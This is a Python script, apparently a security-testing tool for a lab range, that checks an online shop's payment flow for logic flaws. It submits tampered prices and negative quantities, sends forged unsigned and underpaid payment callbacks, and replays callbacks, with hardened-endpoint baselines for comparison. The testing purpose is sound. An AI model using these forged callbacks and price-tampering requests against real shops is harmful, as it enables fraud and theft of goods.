#!/usr/bin/env python3
"""
payment_probe.py -u http://127.0.0.1:18087 [--out out-pay]

支付流程逻辑漏洞探测（stdlib only）：针对「服务端过度信任客户端 / 回调校验不严」的网店支付链，
对订单做分段判定，每段都有「漏洞版命中」与「加固版不误报」两个方向：

  G 隐藏字段        结算页表单里有 type=hidden 的 price/amount 字段 = 可被 Elements 面板改写
  H 接口传参改价    下单请求带 price=0.01 / qty=-1 → 被接受 = 后端不重新核算价格（H3 为加固基线）
  I 返回包欺骗      加固版支付状态对未支付订单不返回内容（前端被骗也拿不到货 = 安全的基线）
  A 成功页复查      未支付订单直接请求成功页 → 返回卡密/内容 = 步骤跳过（服务端未复查支付状态）
  B 回调验签        向回调接口发不带签名的 SUCCESS → 被接受 = 未强制校验签名
  C 金额核对        回调 amount=0.01 / currency=USD → 被接受 = 不核对实付金额与币种
  D 幂等/状态机     对已支付订单重复回调 → 再次发货 = 无状态机、可重放
  E 加固基线        对 /secure 回调发伪造请求 → 必须 400（证明判别非恒真）
  F 合法基线        走正规支付后状态=paid、发货=1（证明流程可用，对照 D 的重复发货）

与浏览器手工自查（F12）的对应：G ↔ Elements 面板找隐藏字段；H ↔ Network「Copy as fetch」改参数重放；
I ↔ Network「Override content」改返回包。脚本验证的是服务端行为，浏览器里的页面表现仍需手工确认。

仅创建自己的测试订单，不触碰真实支付通道。单线程、请求间隔可调。
"""
import argparse
import json
import os
import re
import sys
import time
import urllib.parse
import urllib.request


def req(base, path, data=None, timeout=10):
    body = urllib.parse.urlencode(data).encode() if data else None
    r = urllib.request.Request(base + path, data=body)
    if body:
        r.add_header("Content-Type", "application/x-www-form-urlencoded")
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "ignore")
    except Exception as e:
        return 0, str(e)


def js(body):
    try:
        return json.loads(body)
    except Exception:
        return {}


def new_order(base, sku="card-year"):
    st, body = req(base, "/shop/order", {"sku": sku, "qty": "1"})
    return js(body).get("order_id"), js(body)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-u", "--url", required=True)
    ap.add_argument("--sku", default="card-year")
    ap.add_argument("--rate", type=float, default=5.0, help="每秒请求数上限")
    ap.add_argument("--out", default="out-pay")
    args = ap.parse_args()
    base = (args.url if "//" in args.url else "http://" + args.url).rstrip("/")
    delay = 1.0 / max(args.rate, 0.1)
    findings = []

    def add(check, verdict, evidence):
        findings.append({"check": check, "verdict": verdict, "evidence": evidence})
        print(verdict + " " + check + " - " + evidence)

    # ---- 订单 1：步骤跳过 + 伪造回调 + 重放 ----
    oid1, o1 = new_order(base, args.sku)
    if not oid1:
        add("下单基线", "MISS", "order creation failed: %s" % o1)
        os.makedirs(args.out, exist_ok=True)
        with open(os.path.join(args.out, "report.json"), "w", encoding="utf-8") as f:
            json.dump({"target": args.url, "findings": findings, "hits": 0}, f, ensure_ascii=False, indent=1)
        return 2
    add("下单基线（正常下单可用）", "HIT", "order=%s amount=%s status=%s" % (oid1, o1.get("amount"), o1.get("status")))
    time.sleep(delay)

    # ---- G 隐藏字段：结算页把价格/数量放在表单里交给前端 ----
    st, body = req(base, "/shop/checkout?sku=" + args.sku)
    hidden_price = re.search(r'<input[^>]*type\s*=\s*["\']?hidden["\']?[^>]*name\s*=\s*["\']?(price|total|amount|totalAmount|payMoney)', body, re.I)
    add("G 结算页隐藏字段携带金额（可被 Elements 面板改写）", "HIT" if hidden_price else "MISS",
        "status=%d field=%s" % (st, hidden_price.group(1) if hidden_price else "(none)"))
    time.sleep(delay)

    # ---- H 接口传参改价：下单请求带 price=0.01 / qty=-1 ----
    st, body = req(base, "/shop/order", {"sku": args.sku, "qty": "1", "price": "0.01"})
    j = js(body)
    add("H1 下单接口信任客户端金额（生成 0.01 元订单）", "HIT" if (st == 200 and j.get("amount") == 0.01) else "MISS",
        "status=%d amount=%s" % (st, j.get("amount")))
    time.sleep(delay)
    st, body = req(base, "/shop/order", {"sku": args.sku, "qty": "-1"})
    j = js(body)
    add("H2 下单接口接受负数数量", "HIT" if (st == 200 and isinstance(j.get("amount"), (int, float)) and j.get("amount") < 0) else "MISS",
        "status=%d qty=-1 amount=%s" % (st, j.get("amount")))
    time.sleep(delay)
    st, body = req(base, "/shop/order/secure", {"sku": args.sku, "qty": "1", "price": "0.01"})
    j = js(body)
    st_n, body_n = req(base, "/shop/order/secure", {"sku": args.sku, "qty": "-1"})
    add("H3 加固下单忽略客户端金额并拒绝负数（基线）",
        "HIT" if (st == 200 and j.get("amount") == o1.get("amount") and st_n == 400) else "MISS",
        "price-ignored amount=%s qty-1 status=%d" % (j.get("amount"), st_n))
    time.sleep(delay)

    # ---- I 返回包欺骗：加固版支付状态不随前端状态泄露履约内容 ----
    st, body = req(base, "/shop/status/secure?order_id=" + oid1)
    j = js(body)
    add("I 加固版支付状态对未支付订单不返回内容（基线）", "HIT" if (j.get("paid") is False and not j.get("card_key")) else "MISS",
        "paid=%s card_key=%s" % (j.get("paid"), j.get("card_key")))
    time.sleep(delay)

    st, body = req(base, "/shop/success?order_id=" + oid1)
    j = js(body)
    add("A 成功页未复查支付状态（泄露卡密）", "HIT" if (st == 200 and j.get("card_key")) else "MISS",
        "status=%d order_status=%s card_key=%s" % (st, j.get("status"), j.get("card_key")))
    time.sleep(delay)

    st, body = req(base, "/shop/notify", {"order_id": oid1, "status": "SUCCESS"})
    j = js(body)
    add("B 回调未强制验签（无 sign 被接受）", "HIT" if (st == 200 and j.get("received")) else "MISS",
        "status=%d shipped=%s" % (st, j.get("shipped")))
    time.sleep(delay)

    st, body = req(base, "/shop/notify", {"order_id": oid1, "status": "SUCCESS", "amount": "0.01", "currency": "USD"})
    j = js(body)
    add("C 回调不核对金额/币种（0.01 USD 被接受）", "HIT" if (st == 200 and j.get("received")) else "MISS",
        "status=%d shipped=%s" % (st, j.get("shipped")))
    time.sleep(delay)

    st, body = req(base, "/shop/notify", {"order_id": oid1, "status": "SUCCESS"})
    j = js(body)
    add("D 已支付订单重复回调再次发货（无幂等）", "HIT" if (j.get("shipped", 0) >= 2) else "MISS",
        "shipped=%s" % j.get("shipped"))
    time.sleep(delay)

    # ---- 订单 2：加固版基线 ----
    oid2, _ = new_order(base, "card-week")
    st, body = req(base, "/shop/notify/secure", {"order_id": oid2, "status": "SUCCESS", "amount": "10",
                                                  "currency": "CNY", "merchant": "range-merchant", "sign": "bad"})
    add("E 加固回调拒绝伪造签名（基线）", "HIT" if st == 400 else "MISS", "status=%d body=%s" % (st, body[:50]))
    time.sleep(delay)

    st, body = req(base, "/shop/pay", {"order_id": oid2})
    st2, body2 = req(base, "/shop/status?order_id=" + oid2)
    j2 = js(body2)
    add("F 合法支付后状态=paid（基线）", "HIT" if j2.get("paid") is True else "MISS",
        "pay_status=%d order_paid=%s" % (st, j2.get("paid")))

    hits = sum(1 for f in findings if f["verdict"] == "HIT")
    # 漏洞段：命中即代表存在缺陷；E/F/H3/I 是加固与合法基线，命中代表「防护生效」，不计入漏洞
    VULN_IDS = {"G", "H1", "H2", "A", "B", "C", "D"}
    vuln = [f["check"].split(" ")[0] for f in findings if f["verdict"] == "HIT" and f["check"].split(" ")[0] in VULN_IDS]
    os.makedirs(args.out, exist_ok=True)
    with open(os.path.join(args.out, "report.json"), "w", encoding="utf-8") as f:
        json.dump({"target": args.url, "orders": [oid1, oid2], "findings": findings, "hits": hits,
                   "vulnerable_checks": vuln}, f, ensure_ascii=False, indent=1)
    print("SUMMARY hits=%d/%d vulnerable=%s" % (hits, len(findings), ",".join(vuln) or "none"))
    # 漏洞段 7 条全部命中才算靶场语义完整；对真实目标，任何一条漏洞段命中都应单独上报
    return 0 if len(vuln) == len(VULN_IDS) else 1


if __name__ == "__main__":
    sys.exit(main())
